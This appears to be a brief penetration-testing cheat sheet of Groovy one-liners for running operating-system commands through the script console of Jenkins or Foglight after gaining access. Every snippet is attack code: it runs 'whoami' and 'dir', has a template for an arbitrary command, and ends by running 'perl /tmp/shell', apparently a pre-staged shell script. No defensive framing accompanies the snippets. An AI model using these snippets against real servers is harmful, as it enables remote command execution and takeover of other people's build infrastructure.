Useful when gaining access to Jenkins/Foglight

`print “cmd /c whoami”.execute().text`

`def sout = new StringBuffer(), serr = new StringBuffer()`
`def proc = '[INSERT COMMAND]'.execute()`
`proc.consumeProcessOutput(sout, serr)`
`proc.waitForOrKill(1000)`
`println "out> $sout err> $serr"`



`def cmd = "cmd.exe /c dir".execute();`
`println("${cmd.text}");`


`def command = "perl /tmp/shell"`
`def proc = command.execute()`
`proc.waitFor()`